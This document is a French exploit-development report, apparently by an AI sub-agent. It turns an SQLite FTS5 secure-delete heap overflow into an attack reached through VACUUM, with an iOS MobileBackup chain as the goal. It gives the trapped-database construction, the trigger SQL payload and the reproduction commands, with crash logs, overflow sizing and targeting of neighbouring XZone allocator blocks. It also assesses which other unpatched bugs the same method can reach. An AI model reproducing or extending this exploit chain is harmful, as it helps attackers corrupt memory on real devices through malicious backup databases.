# dml-triggers — DML arbitraire dans `vacuum_db` via trigger : bugs SQLite 3.53.0 exigeant INSERT/UPDATE/DELETE

Sous-agent « dml-triggers », 2026-12-23. Périmètre : `Nobreak/agents/dml-triggers/` et
`/tmp/dml-triggers/`. Aucun autre fichier du dépôt modifié, aucun commit/push, aucun appareil.

**Statut : laboratoire Linux x86_64**, SQLite **3.53.0** (base du fork Apple d'avril 2026),
3.54.0 et 3.55.0 (amalgames officiels et builds ASan de `agents/apple-353`, dans
`/tmp/apple-353`). Rien n'a été testé sur iPhone ; le binaire Apple n'a pas été désassemblé ici
(l'argument est le source-id du 9 avril 2026, antérieur au correctif du 11 août 2026).

---

## 0. Résumé

1. **CVE-2026-119374 (`fts5DoSecureDelete`) reproduit par le chemin exact du VACUUM + trigger**
   (`poc/trig1.db`, sha256 `eb4935f5…`). C'est un **débordement de tas réel** avec un simple
   `VACUUM main INTO` sur connexion READONLY : ASan 3.53.0 → `heap-buffer-overflow`,
   `WRITE of size 1` dans `fts5PutVarint64 ← sqlite3Fts5PutVarint ← fts5DoSecureDelete ←
   fts5FlushSecureDelete ← … ← fts5SpecialInsert('flush') ← fts5UpdateMethod ← sqlite3VdbeExec
   ← execSql ← execSqlF ← sqlite3RunVacuum` ; en non-ASan (glibc) → `malloc(): corrupted top
   size`, rc=134 ; 3.54.0 et 3.55.0 → `fts5: corruption in table "v"` (corrigé).
2. **Mécanisme d'accès inédit** : le levier `CREATE TRIGGER` dans une ligne `sqlite_schema`
   `type='index'` (agents/rtree-trigger) est combiné à une **ligne `type='index'` factice dont
   le `sql` est `CREATE VIRTUAL TABLE v USING fts5(...)`**. `execSql` l'exécute dans `vacuum_db`
   (2e passe du miroir de schéma) et **instancie une table virtuelle FTS5 dans `vacuum_db`** ;
   le trigger, créé dans la même passe, remplit ses tables d'ombre à partir de tables de
   charge utile ordinaires copiées avant, active `secure-delete`
   (`INSERT INTO v(v,rank) VALUES('secure-delete',1)`), fait `DELETE FROM v WHERE rowid=1`,
   puis force le flush (`INSERT INTO v(v) VALUES('flush')`). Le déclenchement a lieu **pendant
   le VACUUM, avant même la fin de la copie**, donc sans attendre le commit.
3. **Taille du débordement** : le PoC public (Abraxas Labs / YEONBA, `yeonba-fts5corruptB-4.hexdb`)
   ne montre qu'un `WRITE of size 1` sous ASan (arrêt au 1er octet). En build instrumenté
   (`tools/dbg_patch.py`, logs/dbg_trace_353.txt), la réécriture du footer fait passer `nPg` de
   **590 à 804** pour un tampon logique `nAlloc = 16 + 590 + 20 = 626` o : la dernière écriture
   est à `aPg+803` = base + 819, soit **194 octets au-delà de l'allocation logique** (193 o
   au-delà du malloc de 634 o du build de labo, qui ajoute 8 o d'en-tête ; en non-ASan, le bloc
   de 804 o est ensuite relu puis réécrit et le tas glibc est corrompu). Sur iOS : requête
   626 → bac XZone **640** (chunk tiny 16 Kio, 25 blocs de 640) ; le débordement atteint le ou
   les blocs voisins.
4. **Portée réelle des autres correctifs DML** :
   - **R-Tree (Issue 7, `rtreeInsertCell`/`nodeRelease`)** : **non atteignable** par ce levier.
     Créer le vtab R-Tree dans `vacuum_db` (2e passe ou ligne `type='table'` rootpage>0) échoue
     sur `no such table: main.rt_rowid` : le module R-Tree résout ses tables d'ombre dans
     `main` (c'est aussi la cause du crash bug 28 de `rtree-trigger`), pas dans `vacuum_db`.
   - **B-tree pages corrompues (`2f7172e8d4` BtreeDelete, `2148d75e39` balance, `b99c7b6b82`
     auto-vacuum COMMIT, `029446353f` page 0xFFFFFFFE)** : **non atteignables** en l'état. Le
     VACUUM ne recopie pas les pages de `main` : il recrée des B-trees propres dans
     `vacuum_db` à partir des lignes (`INSERT INTO vacuum_db.T SELECT * FROM main.T`), et
     `main` est READONLY. Test négatif mesuré : avec la DB corrompue du test `2f7172e8d4` +
     trigger `DELETE FROM t WHERE rowid=9`, `VACUUM` échoue sur `database disk image is
     malformed` sans rapport ASan ; la même DB non corrompue exécute le DELETE dans
     `vacuum_db` (rc=0, 39 lignes restantes, aucun ASan).
   - **FTS3/4 `8a7ca3df4f`** (tailles d'entrées de feuille en i64, merge de segments d'une DB
     malformée) : **théoriquement atteignable** par la même méthode (vtab FTS4 instanciée dans
     `vacuum_db` via ligne `type='index'`, trigger remplissant `%_segdir`/`%_segments` puis
     `INSERT` déclenchant le merge) — **non testé** (aucun test upstream fourni dans le patch).
   - `75f378385c` (reset de schéma différé pendant un constructeur de vtab), `5f020403f0` /
     `b44d57ea37` / `7e4e637d65` (durcissements schémas corrompus) : non testés, faible priorité.

---

## 1. Liste des correctifs 3.53.0 → 3.55.0/trunk (dossier `/tmp/apple-353/patches`)

`DML` = nécessite INSERT/UPDATE/DELETE/COMMIT ; `Trigger` = atteignable pendant le VACUUM via
le trigger injecté (DML sur `vacuum_db`) ; `SELECT` = atteignable par le SELECT smuggled déjà
connu (traité par `apple-353`, `vdbe-target`, `fts5-filter`).

| Commit | Date | Sujet | DML ? | Trigger ? | Statut ici |
| --- | --- | --- | --- | --- | --- |
| `fce5d43893` | 4 déc. | FTS5 `fts5PoslistFilterCallback` : WRITE 2056 o (réel 7 o, amplifiable) | non | — | déjà reproduit (`apple-353`, `fts5-filter`) |
| `7379e92434` | 4 déc. | `INSERT…RETURNING` dans `execSql` (VACUUM) | non (SQL de schéma) | — | boucle infinie (`apple-353`) |
| `0bd04ade37` | 3 déc. | FTS5 `ORDER BY rowid DESC` : détection de corruption | non | — | requête |
| `e6289517ea` | 8 déc. | collision `sqlite_autoindex_*` : UAF au chargement | non | — | déjà reproduit (`apple-353`) |
| `152da2a612` | 18 déc. | `fts5MergePrefixLists` : `nOut` en i64 | non | — | requête/merge |
| `16f67c7617` | 18 déc. | FTS5 `tokendata` : UAF lecture 1 o | non | — | déjà reproduit (`apple-353`) |
| `9191c5ff86` | 18 déc. | FTS5 : surlecture 1 o | non | — | requête |
| `a15b130777` | 18 déc. | FTS5 `fts5IndexExtractColset` : corruption | non | — | non reproduit sur 3.53.0 (`apple-353`) |
| `b9551f9346` | 18 déc. | FTS3 jetons différés : WRITE 1 o | non | — | déjà reproduit (`apple-353`) |
| `d829805113` | 18 déc. | FTS3 `NEAR` : WRITE | non | — | non reproduit sur 3.53.0 (`apple-353`) |
| `ba0c2b9d4a` | 18 déc. | FTS5 infix : surlecture (fonction C requise) | non | — | non atteignable en SQL seul |
| `2148d75e39` | 18 déc. | `balance()` : parent ne pointe plus vers la page | **oui** | non (B-tree propre dans vacuum_db) | **non atteignable** (test négatif §3) |
| `b955…`/`b99c7b6b82` | 19 déc. | auto-vacuum COMMIT : UAF | **oui** | non | non atteignable (raison §3) |
| `2f7172e8d4` | 20 déc. | `sqlite3BtreeDelete` : cellule hors page | **oui** | non | **non atteignable** (test négatif §3) |
| `029446353f` | 19 déc. | page max 0xFFFFFFFE | oui | non | non testé (fichier sparse 2 To) |
| `8a7ca3df4f` | 19 déc. | FTS3/4 : tailles de feuilles en i64 (merge) | **oui** | **oui (théorique)** | **non testé** |
| `bc35c61923` | 20 déc. | `BtreeTransferRow` : amplification | non | — | déjà testé (`apple-353`) |
| `acebb1be43`/`077dcbfba7` | 19 déc. | VACUUM : préfixes `execSql`, `sqlite3VtabRollback` | non | — | bug 28 (`rtree-trigger`) |
| `61978d90eb` | 2 oct. | texte SQL en trop dans `sqlite_schema.sql` | non | — | déjà testé (`apple-353`) |
| `5f020403f0`, `7e4e637d65`, `b44d57ea37`, `75f378385c` | 22 déc. | durcissements schémas corrompus / reset différé | non | — | non testés |
| **CVE-2026-119374** (`d9de6eedbe`, 11 août, dans 3.54.0) | 11 août | FTS5 `fts5DoSecureDelete` : overflow de tas au DELETE (secure-delete) | **oui** | **OUI — reproduit** | **§2** |

Note : les correctifs mai–août (WAL, super-journal, etc.) ne sont pas dans ce dossier ; ils ne
sont pas de type DML (piste sidecars).

---

## 2. CVE-2026-119374 via VACUUM + trigger (fait principal)

### 2.1 Bug

`fts5DoSecureDelete()` (sqlite3.c:255287 en 3.53.0) réécrit le footer d'une feuille FTS5 après
suppression d'une entrée, en mode `secure-delete`. Après `iPgIdx -= nShift; nPg = iPgIdx;`, la
boucle sur les `nIdx` varints du footer accumule `iKeyIn` dans un `int` 32 bits sans borne et
écrit chaque delta avec `sqlite3Fts5PutVarint(&aPg[nPg], …)` **sans vérifier `nPg` ni
`iKeyIn` par rapport à la taille d'origine de la page**. Un footer forgé fait dépasser
`nPg` de la page et de l'allocation `Fts5Data` (16 o + nn + 20 o de padding). Correctif :
`iKeyIn` en i64, variable `nNewPg` séparée, rejet `iKeyIn > nPg`
(`d9de6eedbe918c074c7556400fa21df5960704d9`, Fossil `9cd4f9e920`, dans 3.54.0).

Source du PoC : Abraxas Labs / YEONBA, `abraxas/sqlite-fts5-securedel`
(`lab/yeonba-fts5corruptB-4.hexdb`, `lab/poc.py`) ; hexdb copié dans
`poc/yeonba-fts5corruptB-4.hexdb`, décodé en `poc/poc.db` (5 120 o, sha256 `6403bc6c…`) :
vtab FTS5 `t(a, detail=column, prefix='2 3 4')`, `t_config` = `secure-delete=1`, `version=4`,
une ligne `rowid=1` ; la feuille forgée est `t_data.id = 137438953473` (segid 1, page 1).

### 2.2 Déclenchement direct (contrôle)

```sh
cp poc.db /tmp/d.db; /tmp/apple-353/sqlite3_353_asan /tmp/d.db "DELETE FROM t WHERE rowid=1;"
```

- **3.53.0 ASan** : `heap-buffer-overflow`, `WRITE of size 1`, `0 bytes after 640-byte region`
  (allocation : 8 o d'en-tête SQLite + 16 + 596 + 20), pile :
  `fts5PutVarint64 ← sqlite3Fts5PutVarint ← fts5DoSecureDelete ← fts5FlushSecureDelete ←
  fts5FlushOneHash ← fts5IndexFlush ← sqlite3Fts5IndexSync ← sqlite3Fts5StorageSync ←
  sqlite3Fts5FlushToDisk ← fts5SyncMethod ← sqlite3VtabSync ← vdbeCommit ← sqlite3VdbeHalt`.
  (`logs/direct_delete_353_asan.txt`)
- **3.54.0 / 3.55.0** : `fts5: corruption in table "t"`, rc=1 (`logs/direct_delete_354.txt`,
  `logs/direct_delete_355.txt`).

### 2.3 Base piégée `trig1.db` (VACUUM + trigger)

`poc/trig1.db` (28 672 o, sha256 `eb4935f5a408f7b1a212daebedb60d2856d0f3625f1b8ddf7f32d33a4e6d22c0`,
générée par `poc/build_trig1.sh`) contient :
- des tables ordinaires `p_data`, `p_idx`, `p_content`, `p_docsize`, `p_config` : copies des
  tables d'ombre FTS5 de `poc.db` (blocs forgés inclus) ;
- une table `src(x)` (= ancre du trigger) ;
- dans `sqlite_schema` (via `PRAGMA writable_schema=ON`, construite avec `.dbconfig defensive off`) :
  - ligne `type='index'`, `name='vcreate'`, `sql = CREATE VIRTUAL TABLE v USING fts5(a,detail=column,prefix='2 3 4')` ;
  - ligne `type='index'`, `name='tr'`, `tbl_name='src'`, `sql = CREATE TRIGGER tr AFTER INSERT ON src BEGIN … END`.

Corps du trigger (exécuté dans `vacuum_db` pendant `VACUUM main INTO`) :

```sql
INSERT INTO v_data    SELECT * FROM p_data;
INSERT INTO v_idx     SELECT * FROM p_idx;
INSERT INTO v_content SELECT * FROM p_content;
INSERT INTO v_docsize SELECT * FROM p_docsize;
INSERT INTO v_config  SELECT * FROM p_config;
INSERT INTO v(v, rank) VALUES('secure-delete', 1);   -- fts5SpecialInsert : bSecureDelete=1
DELETE FROM v WHERE rowid=1;                          -- xUpdate FTS5 (pending terms)
INSERT INTO v(v) VALUES('flush');                     -- fts5SpecialInsert -> sqlite3Fts5FlushToDisk
```

Déroulé dans `sqlite3RunVacuum` (3.53.0) :
1. 1re passe `execSql` (`type='table'`, rootpage>0) : crée `p_*` et `src` dans `vacuum_db` ;
2. 2e passe `execSql` (`type='index'`) : exécute `CREATE VIRTUAL TABLE v …` (xCreate FTS5 crée
   `v_data`, `v_idx`, `v_content`, `v_docsize`, `v_config` dans `vacuum_db`) puis crée le
   trigger `tr` ;
3. copie `INSERT INTO vacuum_db.T SELECT * FROM main.T` : `p_*` sont copiées avant `src` ; à la
   copie de `src`, le trigger s'exécute, remplit les tables d'ombre de `v`, active
   `secure-delete`, supprime `rowid=1`, flushe → `fts5FlushSecureDelete` →
   `fts5DoSecureDelete` sur la feuille forgée.

Le `sqlite_schema` de `trig1.db` n'est pas ouvrable normalement (`malformed database schema
(vcreate)` avec un `SELECT`), mais le `VACUUM` l'accepte et va jusqu'au trigger (même
comportement que `o1.db` de `rtree-trigger`). Après le débordement, la copie de `v_data` depuis
`main.v_data` (inexistante) échoue — sans importance, l'écriture a déjà eu lieu.

### 2.4 Résultats mesurés

Commande : `BIN "file:trig1.db?mode=ro" "VACUUM main INTO 'out.db';"` (connexion READONLY).

- **3.53.0 ASan** (`logs/vacuum_trigger_353_asan.txt`) : `heap-buffer-overflow`, `WRITE of size
  1` à `0 bytes after 640-byte region`, pile :
  `fts5PutVarint64 ← sqlite3Fts5PutVarint ← fts5DoSecureDelete ← fts5FlushSecureDelete ←
  fts5FlushOneHash ← fts5IndexFlush ← sqlite3Fts5IndexSync ← sqlite3Fts5StorageSync ←
  sqlite3Fts5FlushToDisk ← fts5SpecialInsert ← fts5UpdateMethod ← sqlite3VdbeExec ← execSql ←
  execSqlF ← sqlite3RunVacuum:161479 ← OP_Vacuum`. rc=1 (abort ASan).
- **3.53.0 non-ASan** (`logs/vacuum_trigger_353_nonasan.txt`) : `malloc(): corrupted top size`,
  rc=134 (abort glibc) — le débordement dépasse la simple marge.
- **3.54.0 / 3.55.0** (`logs/vacuum_trigger_354.txt`, `logs/vacuum_trigger_355.txt`) :
  `fts5: corruption in table "v"`, rc=1 (le chemin est le même, le contrôle `iKeyIn > nPg` du
  correctif l'arrête proprement).

### 2.5 Taille et contenu du débordement (build instrumenté)

`tools/dbg_patch.py` ajoute des impressions `[F5READ]` (rowid, nByte, nAlloc) dans
`fts5DataRead` et `[SEC] before/after` autour de la boucle du footer dans `fts5DoSecureDelete`.
Trace `logs/dbg_trace_353.txt` (3.53.0 non-ASan, `VACUUM` sur `trig1.db`) :

```
[F5READ] rowid=137438953473 nByte=649 nAlloc=685
[SEC] before: nPg=649 iPgIdx=75 nIdx=574 ...   after: nPg=639
... (le DELETE de rowid=1 retire les termes un par un : nByte 649 → 639 → … → 590)
[F5READ] rowid=137438953473 nByte=590 nAlloc=626
[SEC] before: nPg=590 iPgIdx=22 nIdx=568 iOff=10 iNextOff=19 nShift=9 iDelKeyOff=13 bDel=0
[SEC] after: nPg=804 iPgIdx=13 nIdx=568
...
malloc(): corrupted top size
```

- Allocation logique = `szData(16) + nByte + FTS5_DATA_PADDING(20)`. Pour `nByte=590`,
  `nAlloc=626` ; la boucle écrit jusqu'à `nPg=804` dans `aPg` (situé à +16 de l'allocation
  logique) : dernière écriture à `aPg+803`, soit 819 o après le pointeur `Fts5Data`, donc
  **194 octets au-delà de l'allocation logique** (193 o au-delà du malloc de 634 o du build
  de labo non-ASan, qui ajoute 8 o d'en-tête ; sur iOS, `malloc_type_zone_malloc(zone, 626)`
  exact → 194 o hors du bloc de 626 o, avant même la relecture du bloc de 804 o).
- Le PoC ASan n'affiche que le premier octet hors borne (`WRITE of size 1`) : la vraie taille
  est masquée par l'arrêt immédiat d'ASan.
- Contenu écrit : des varints FTS5 (`sqlite3Fts5PutVarint`, 1 à 9 octets) calculés depuis les
  entrées du footer forgé (`iKeyIn` 32 bits qui déborde, deltas négatifs → varints 9 octets).
  Le contenu est donc **partiellement contrôlé** par le footer de la feuille `t_data` (mêmes
  questions d'exploitation que CVE-2026-154740 : voisin XZone, PAC, etc.) ; non étudié plus
  loin ici.
- **Classe XZone iOS** : `nAlloc=626` → prochain bac de `__xzm_bin_sizes_step2` = **640 o**
  (0x280 ; cf. `agents/allocator-273/tools/xzm_sizes.py`) → chunk **tiny 16 Kio**, 25 blocs de
  640. Un débordement de ~194 o écrit dans le ou les blocs voisins du même chunk (début du bloc
  suivant). Aucun test iPhone.
- Variante non-ASan du chemin direct : `DELETE FROM t WHERE rowid=1` sur `poc.db` abîme
  aussi le tas (non mesuré en détail ; le chemin trigger donne la mesure).

---

## 3. Autres correctifs DML : atteignabilité (faits et tests négatifs)

### 3.1 R-Tree (Issue 7, `rtreeInsertCell`/`nodeRelease`) — non atteignable

Deux tentatives :
- Ligne `type='index'` avec `sql = CREATE VIRTUAL TABLE rt USING rtree(id, x1, x2)` (2e passe
  `execSql`) : `xCreate` échoue **`no such table: main.rt_rowid`** (`logs/rtree_pass2_353.txt`)
  — le module R-Tree construit ses requêtes internes sur `main`, pas sur la base du vtab.
- Ligne `type='table'` avec `rootpage=2` (comme `o1.db` de `rtree-trigger`) : le vtab est créé
  dans `vacuum_db`, mais `xUpdate` (`INSERT INTO r …`) échoue de la même façon sur
  `no such table: main.r_rowid`, avant tout `UPDATE OR REPLACE` utile.
Conclusion : le DML via trigger sur R-Tree dans `vacuum_db` ne peut pas exécuter Issue 7.
(Le crash bug 28 de `rtree-trigger` reste un oracle de crash, pas ce bug.)

### 3.2 B-tree pages corrompues (`2f7172e8d4`, `2148d75e39`, `b99c7b6b82`, `029446353f`) — non atteignables

Raison : `VACUUM` **reconstruit** chaque table de `vacuum_db` par `INSERT … SELECT` depuis
`main` (tri/copie logique) ; les pages B-tree corrompues de `main` ne sont jamais copiées
telles quelles, et `main` est ouverte READONLY (DML → erreur, cf. T7 de `rtree-trigger`). Un
trigger qui fait `DELETE`/`INSERT` dans `vacuum_db` opère donc sur des B-trees sains.

Test négatif (reproduction du test upstream `2f7172e8d4`, DB corrompue : page 4 de l'index `i`
de `t`, « cellule à 4000 » ; trigger injecté `AFTER INSERT ON z` → `DELETE FROM t WHERE rowid=9`) :
- DB avec la page corrompue (`neg.db`, non conservée) : `VACUUM main INTO` → `database disk
  image is malformed`, **aucun rapport ASan** (`logs/neg_btree_corrupt_trigger_asan.txt`).
- Même DB **sans** la corruption de page (`neg4.db` équivalent) : `VACUUM` rc=0, le trigger
  s'exécute, `t` a 39 lignes dans la sortie, **aucun ASan** (`logs/neg_btree_clean_trigger_asan.txt`).

`b99c7b6b82` (auto-vacuum COMMIT) et `2148d75e39` (balance parent) reposent sur la même
condition (page corrompue dans la base modifiée) : non atteignables par le trigger dans
`vacuum_db` ; `029446353f` exige en plus un fichier sparse de ~2 To (non testé).

### 3.3 FTS3/4 `8a7ca3df4f` — atteignable en théorie, non testé

Le patch ne fournit pas de test SQL et aucun PoC public n'a été copié ici. Le même montage que
§2 pourrait instancier une table FTS4 dans `vacuum_db` (ligne `type='index'`
`CREATE VIRTUAL TABLE f USING fts4(...)`) puis un trigger remplirait `f_segdir`/`f_segments`
depuis des tables de charge utile et ferait un `INSERT`/`UPDATE` pour déclencher le merge de
segments (chemin `fts3SegWriterAdd`, `nReq` en i64). Reste à construire (nécessite un format
de segment FTS3/4 forgé).

---

## 4. Ce que ça change pour la chaîne MobileBackup

- Le levier trigger ne se limite donc pas à des tables ordinaires : **il permet d'exécuter de
  la DML FTS5 (DELETE/INSERT/UPDATE) dans `vacuum_db`** sur des tables d'ombre forgées, et
  d'atteindre les correctifs absents du fork Apple qui exigent du DML. CVE-2026-119374 (corrigé
  le 11 août 2026, donc absent du fork du 9 avril) est **reproduit par le chemin exact
  `VACUUM main INTO` READONLY**, avec un débordement de tas ≥ 194 o au-delà d'une allocation de
  626 o (bac XZone 640) — pendant le VACUUM, sans commit nécessaire.
- Contraintes à garder en tête : la DB piégée n'est pas une base « propre » (schéma
  volontairement incohérent ; `SELECT` ordinaire → malformed), mais le VACUUM de BackupAgent2
  l'accepte comme pour `o1.db`/Test B ; la base de sortie n'est pas produite (le VACUUM
  retourne une erreur après le débordement) — sans importance pour un primitif mémoire, à
  condition que le processus continue après l'écriture (non testé sur iOS).
- Le contenu du débordement est un encodage varint contraint (footer forgé) ; la cible XZone
  (bloc voisin de 640 o, chunk tiny 16 Kio) et le contrôle de l'objet voisin restent à
  étudier, comme pour CVE-2026-154740 / `fce5d43893`.

---

## 5. Fichiers livrés (tous dans `agents/dml-triggers/`)

```text
RAPPORT.md
poc/yeonba-fts5corruptB-4.hexdb   hexdb public Abraxas Labs/YEONBA (source citée)
poc/hex2db.py                     décodeur hexdb -> poc.db
poc/poc.db                        DB FTS5 forgée (5 120 o, sha256 6403bc6c…)
poc/build_trig1.sh                construit trig1.db (SQL complète, reproductible)
poc/trig1.db                      DB piégée VACUUM + trigger (28 672 o, sha256 eb4935f5…)
poc/run_poc.sh                    rejoue DELETE direct + VACUUM trigger (3.53 ASan/non-ASan, 3.54, 3.55)
tools/dbg_patch.py                instrumentation [F5READ]/[SEC] de fts5DataRead/fts5DoSecureDelete
logs/direct_delete_353_asan.txt   ASan DELETE direct (WRITE 1 o, région 640 o)
logs/direct_delete_354.txt        sortie 3.54.0
logs/direct_delete_355.txt        sortie 3.55.0
logs/vacuum_trigger_353_asan.txt  ASan VACUUM + trigger (pile complète jusqu'à sqlite3RunVacuum)
logs/vacuum_trigger_353_nonasan.txt  glibc malloc(): corrupted top size (rc=134)
logs/vacuum_trigger_354.txt       fts5: corruption in table "v"
logs/vacuum_trigger_355.txt       fts5: corruption in table "v"
logs/dbg_trace_353.txt            trace instrumentée (nPg 590 -> 804, nAlloc 626)
logs/neg_btree_corrupt_trigger_asan.txt   test négatif 2f7172e8d4 (malformed, pas d'ASan)
logs/neg_btree_clean_trigger_asan.txt     même trigger sans corruption (rc=0, 39 lignes, pas d'ASan ; note)
logs/rtree_pass2_353.txt          échec R-Tree dans vacuum_db (no such table: main.rt_rowid)
```

Reproduire : `sh poc/build_trig1.sh` puis `sh poc/run_poc.sh` (nécessite les builds
`/tmp/apple-353/sqlite3_353*`, `sqlite3_354`, `sqlite3_355`, cf. `agents/apple-353/build.sh`).

---

## 6. Limites / non fait

- Aucun test iPhone ; aucun désassemblage du binaire Apple 27.3 pour `fts5DoSecureDelete`
  (l'argument est le source-id `2026-04-09 …aapl` antérieur au correctif du 11 août 2026 et la
  reproduction sur 3.53.0 upstream).
- La taille maximale du débordement (au-delà des 194 o mesurés) et le contrôle exact des
  octets écrits n'ont pas été optimisés (footer forgé à façon non étudié).
- Les bugs btree DML sont déclarés non atteignables par ce levier pour la raison structurelle
  du §3.2 ; seul `2f7172e8d4` a un test négatif complet, `2148d75e39`/`b99c7b6b82` reposent sur
  la même condition (non testés un par un).
- FTS3/4 `8a7ca3df4f` et les durcissements du 22 déc. ne sont pas testés.
- Pas de fichier `-wal`/`-journal` (piste séparée).
